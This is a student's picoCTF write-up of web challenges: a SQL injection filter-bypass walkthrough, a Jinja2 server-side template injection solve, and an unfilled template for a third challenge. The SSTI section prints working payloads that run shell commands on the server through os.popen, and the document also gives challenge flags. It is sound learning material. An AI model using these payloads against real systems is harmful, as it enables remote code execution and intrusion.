# 1. Web Gauntlet

> Description
Can you beat the filters?
Log in as admin http://shape-facility.picoctf.net:61019/ http://shape-facility.picoctf.net:61019/filter.php

## Solution:

- First i can see the website displays the command which is executed i.e. the SQL query ![Image](image-4.png)
- Now I just injected the following code so that it ignores the latter part of code where password is required. 
![alt text](image-5.png)
- The filters page has updated and the new filters are `or and like = --`
- So instead of `--` we use `;` to end the block
![alt text](image-6.png)
- The filters page has updated and new filters are `or and = like > < --`
- So we are using `;` again
![alt text](image-7.png)
- The filters page has updated and new filters are `or and = like > < -- admin`
- So we can use concatenate to break admin so that our text is undetected 
![alt text](image-8.png)
- Next can also be treated with similar solution
![alt text](image-9.png)
![alt text](image-10.png)
## Flag:

```
picoCTF{y0u_m4d3_1t_79a0ddc6}
```

## Concepts learnt:

-Comments in SQL are of type `--` or multiline `/* */`
- Some useful things for CTF's
- PostgreSQL / SQLite
    'hello' || ' world'        -- Concatenate
    'hello' LIKE 'h%'          -- Pattern match
    'hello' GLOB 'h*'          -- SQLite pattern
    'hello' IN ('hi', 'hello') -- Check in list
    'hello' || UPPER('sql')    -- Mix literal + function
    'hello' = 'HELLO'          -- Comparison
    'hello' != 'bye'           -- Not equal
    'hello' || TRIM('  yo  ')  -- Append trimmed string
    'hello' ~ '^h'             -- Regex match (PostgreSQL)
    'hello' IS NOT NULL        -- Null check
    'hello' COLLATE NOCASE     -- Change collation

## Resources:

- [W3 Schools](https://www.w3schools.com/sql/sql_syntax.asp)
- [Web Exploit CTF](https://ctf101.org/web-exploitation/sql-injection/what-is-sql-injection/)


***

# 2. SSTI1

> I made a cool website where you can announce whatever you want! Try it out!
Additional details will be available after launching your challenge instance.
Hint 
Server Side Template Injection

## Solution:

- tested {{3*3}} and it gave me 9 which shows that this site is capable to Server Side Template Injection
- Then tried some standard exploit commands like: 
- `{{config}}`
> Config {'DEBUG': False, 'TESTING': False, 'PROPAGATE_EXCEPTIONS': None, 'SECRET_KEY': None, 'PERMANENT_SESSION_LIFETIME': datetime.timedelta(days=31), 'USE_X_SENDFILE': False, 'SERVER_NAME': None, 'APPLICATION_ROOT': '/', 'SESSION_COOKIE_NAME': 'session', 'SESSION_COOKIE_DOMAIN': None, 'SESSION_COOKIE_PATH': None, 'SESSION_COOKIE_HTTPONLY': True, 'SESSION_COOKIE_SECURE': False, 'SESSION_COOKIE_SAMESITE': None, 'SESSION_REFRESH_EACH_REQUEST': True, 'MAX_CONTENT_LENGTH': None, 'SEND_FILE_MAX_AGE_DEFAULT': None, 'TRAP_BAD_REQUEST_ERRORS': None, 'TRAP_HTTP_EXCEPTIONS': False, 'EXPLAIN_TEMPLATE_LOADING': False, 'PREFERRED_URL_SCHEME': 'http', 'TEMPLATES_AUTO_RELOAD': None, 'MAX_COOKIE_SIZE': 4093}
- `{{app}}`
> Nothing
- `{{self}}`
> TemplateReference None
- `{{self.__dict__}}`
> '_TemplateReference__context': <Context {'range': <class 'range'>, 'dict': <class 'dict'>, 'lipsum': <function generate_lorem_ipsum at 0x77e7bb551160>, 'cycler': <class 'jinja2.utils.Cycler'>, 'joiner': <class 'jinja2.utils.Joiner'>, 'namespace': <class 'jinja2.utils.Namespace'>, 'url_for': <bound method Flask.url_for of <Flask 'app'>>, 'get_flashed_messages': <function get_flashed_messages at 0x77e7bb5b18b0>, 'config': <Config {'DEBUG': False, 'TESTING': False, 'PROPAGATE_EXCEPTIONS': None, 'SECRET_KEY': None, 'PERMANENT_SESSION_LIFETIME': datetime.timedelta(days=31), 'USE_X_SENDFILE': False, 'SERVER_NAME': None, 'APPLICATION_ROOT': '/', 'SESSION_COOKIE_NAME': 'session', 'SESSION_COOKIE_DOMAIN': None, 'SESSION_COOKIE_PATH': None, 'SESSION_COOKIE_HTTPONLY': True, 'SESSION_COOKIE_SECURE': False, 'SESSION_COOKIE_SAMESITE': None, 'SESSION_REFRESH_EACH_REQUEST': True, 'MAX_CONTENT_LENGTH': None, 'SEND_FILE_MAX_AGE_DEFAULT': None, 'TRAP_BAD_REQUEST_ERRORS': None, 'TRAP_HTTP_EXCEPTIONS': False, 'EXPLAIN_TEMPLATE_LOADING': False, 'PREFERRED_URL_SCHEME': 'http', 'TEMPLATES_AUTO_RELOAD': None, 'MAX_COOKIE_SIZE': 4093}>, 'request': <Request 'http://rescued-float.picoctf.net:61590/announce' [POST]>, 'session': <NullSession {}>, 'g': <flask.g of 'app'>} of None

- Standard command `{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('whoami').read() }}` was used by me 
> root
- So, now since I know this command is using standard os module... i can run some custom commands :>
- `{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('ls').read() }}`
> __pycache__ app.py flag requirements.txt
- `{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('cat flag').read() }}`
> picoCTF{s4rv3r_s1d3_t3mp14t3_1nj3ct10n5_4r3_c001_9451989d}

## Flag:

```
picoCTF{s4rv3r_s1d3_t3mp14t3_1nj3ct10n5_4r3_c001_9451989d}
```

## Concepts learnt:

- To know if a website allows `Server Side Template Injection` we can enter something like `{{3*3}}` and checking inspect or Ctrl+U to know the source code of updated page we can see the chnage as 9 instead of {{3*3}}. 
- This is Jinja2 (Python) template because:
```
{{7*7}} -> 49
{{7*'7'}} -> 7777777
```
- If it had been Twig (PHP) then:
```
{{7*7}} -> 49
{{7*'7'}} -> 49
```
- If it had been ERB (Ruby) then: 
```
<%= 7*7 %> -> 49
```
- Standard payload that can be checked is ``{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('whoami').read() }}``
- `{{''.__class__.__base__.__subclasses__()[141].__init__.__globals__['sys'].modules['os'].popen("id").read()}}`

## Resources:

- [Server Side Template Injection with Jinja2](https://onsecurity.io/article/server-side-template-injection-with-jinja2/)
- [PortSwinger](https://portswigger.net/web-security/server-side-template-injection#what-is-server-side-template-injection)
- [PortSwinger](https://www.youtube.com/watch?v=p6ElHfcnlSw)
- [pwnfunction](https://www.youtube.com/watch?v=SN6EVIG4c-0&t=145s)

***

# 3. Cookies

> Put in the challenge's description here

## Solution:

- Include as many steps as you can with your thought process
- You **must** include images such as screenshots wherever relevant.

```
put codes & terminal outputs here using triple backticks

you may also use ```python for python codes for example
```

## Flag:

```
picoCTF{}
```

## Concepts learnt:

- Include the new topics you've come across and explain them in brief
- 

## Notes:

- Include any alternate tangents you went on while solving the challenge, including mistakes & other solutions you found.
- 

## Resources:

- Include the resources you've referred to with links. [example hyperlink](https://google.com)
